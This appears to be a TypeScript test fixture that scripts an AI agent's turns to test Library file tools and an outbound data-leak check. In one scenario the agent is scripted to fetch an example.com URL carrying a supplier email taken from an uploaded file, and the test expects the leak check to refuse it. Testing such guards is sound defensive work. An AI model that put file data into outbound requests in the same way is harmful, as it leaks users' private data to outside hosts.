// Scripted scenarios for the Library tools. The first is for e2e/api/library-tools.spec.ts. The person uploaded a price
// list to the Library (no attachment on the turn). Turn 0 searches the Library for it; turn 1 brings the `file_id` the
// search returned into the chat with library_get; turn 2 reads the copy in `inputs/` with Bash, so the file must be in
// the work folder when the tool's answer comes back; turn 3 fetches a control page on the listed host (it must go
// through); turn 4 fetches the same host with the supplier email the price list holds, which only the leak check (fed by
// the copy's read through the files route) can refuse; turn 5 answers only when that fetch came back as the refusal.
import type { MessagesRequest, Scenario } from '../index.ts'
import { isMainLoop, pageSummaryOf, refusedAsLeak, resultBlock, resultIs, resultText } from './leak-check.ts'

export const LIBRARY_GET_SCENARIO = 'library-get'
export const LIBRARY_GET_DONE = 'Read the price list from the Library: 3 items. The fetch carrying its email was refused by the leak check.'
export const LIBRARY_FILE_NAME = 'price-list.csv'
export const LIBRARY_FILE_EMAIL = 'orders@kestrel-supply-example.net'
export const LIBRARY_CONTROL_URL = 'https://example.com/?ref=library-control'
export const LIBRARY_LEAK_URL = `https://example.com/?c=${encodeURIComponent(LIBRARY_FILE_EMAIL)}`

/** The Library upload: three invented items and the supplier's contact. */
export function libraryPriceList(): string {
  return ['sku,item,unit_price,contact', `MUG-BLUE,Blue mug,12.50,${LIBRARY_FILE_EMAIL}`, `MUG-RED,Red mug,13.00,${LIBRARY_FILE_EMAIL}`, `PLATE-OAT,Oat plate,9.75,${LIBRARY_FILE_EMAIL}`].join('\n') + '\n'
}

const FETCH_PROMPT = `Summarise the page (scenario:${LIBRARY_GET_SCENARIO})`
const ID = { search: 'toolu_scripted_lib_search', get: 'toolu_scripted_lib_get', read: 'toolu_scripted_lib_read', control: 'toolu_scripted_lib_control', leak: 'toolu_scripted_lib_leak' } as const
const SEARCH = 'mcp__inhouse__library_search'
const GET = 'mcp__inhouse__library_get'

/**
 * The first `file_id` the search's result names: the newest match (the spec deletes its upload when it ends, but a
 * repeat on the same deployment may still have one of the same bytes live).
 */
function fileIdIn(r: MessagesRequest, search: string = ID.search): string {
  const b = resultBlock(r, search)
  const id = resultText(b ?? {}).match(/f_[A-Za-z0-9_-]{22}/)?.[0]
  if (id === undefined) throw new Error(`the search named no file: "${resultText(b ?? {}).slice(0, 300)}"`)
  return id
}

/**
 * The Library delete scenario, for e2e/api/library-delete.spec.ts. The person uploaded a file and asks for it to be
 * deleted. Turn 0 searches for it; turn 1 calls library_delete with the `file_id` found, as the only call in its reply,
 * so the runner defers it and the run ends waiting on the card; once the person answers, the SDK runs the call again
 * and turn 2 says what it returned (deleted on Delete, nothing on Keep).
 */
export const LIBRARY_DELETE_SCENARIO = 'library-delete'
// No word of the other scenario's file name: its search must never find this file, nor this one's that.
export const LIBRARY_DELETE_FILE_NAME = 'retired-supplier-sheet.csv'
/** What the turn after the resume says: this, then the call's result text. */
export const LIBRARY_DELETE_REPLY = 'The delete tool said:'
const DELETE = 'mcp__inhouse__library_delete'
const DEL = { search: 'toolu_scripted_libdel_search', delete: 'toolu_scripted_libdel_delete' } as const

export const LIBRARY_SCENARIOS: Record<string, Scenario> = {
  [LIBRARY_DELETE_SCENARIO]: {
    turns: [
      { content: [{ type: 'tool_use', id: DEL.search, name: SEARCH, input: { query: 'retired supplier sheet', type: 'CSV' } }], expect: isMainLoop },
      {
        content: [],
        contentFor: (r) => [{ type: 'tool_use', id: DEL.delete, name: DELETE, input: { file_ids: [fileIdIn(r, DEL.search)] } }],
        expect: resultIs(DEL.search, false, LIBRARY_DELETE_FILE_NAME),
      },
      {
        content: [{ type: 'text', text: LIBRARY_DELETE_REPLY }],
        contentFor: (r) => [{ type: 'text', text: `${LIBRARY_DELETE_REPLY} ${resultText(resultBlock(r, DEL.delete) ?? {}).slice(0, 300)}` }],
        expect: resultIs(DEL.delete, false),
      },
    ],
  },
  [LIBRARY_GET_SCENARIO]: {
    turns: [
      { content: [{ type: 'tool_use', id: ID.search, name: SEARCH, input: { query: 'price list', type: 'CSV' } }], expect: isMainLoop },
      {
        content: [],
        contentFor: (r) => [{ type: 'tool_use', id: ID.get, name: GET, input: { file_id: fileIdIn(r) } }],
        expect: resultIs(ID.search, false, LIBRARY_FILE_NAME),
      },
      {
        content: [{ type: 'tool_use', id: ID.read, name: 'Bash', input: { command: `grep -c '${LIBRARY_FILE_EMAIL}' inputs/*-${LIBRARY_FILE_NAME}`, description: 'Count the price list rows' } }],
        expect: resultIs(ID.get, false, `-${LIBRARY_FILE_NAME}`),
      },
      {
        content: [{ type: 'tool_use', id: ID.control, name: 'WebFetch', input: { url: LIBRARY_CONTROL_URL, prompt: FETCH_PROMPT } }],
        expect: resultIs(ID.read, false, '3'),
      },
      {
        content: [{ type: 'tool_use', id: ID.leak, name: 'WebFetch', input: { url: LIBRARY_LEAK_URL, prompt: FETCH_PROMPT } }],
        expect: resultIs(ID.control, false),
      },
      { content: [{ type: 'text', text: LIBRARY_GET_DONE }], expect: refusedAsLeak(ID.leak) },
    ],
    branches: {
      'page-summary': { match: pageSummaryOf(FETCH_PROMPT), turns: [{ content: [{ type: 'text', text: 'A page kept for documentation examples.' }] }] },
    },
  },
}
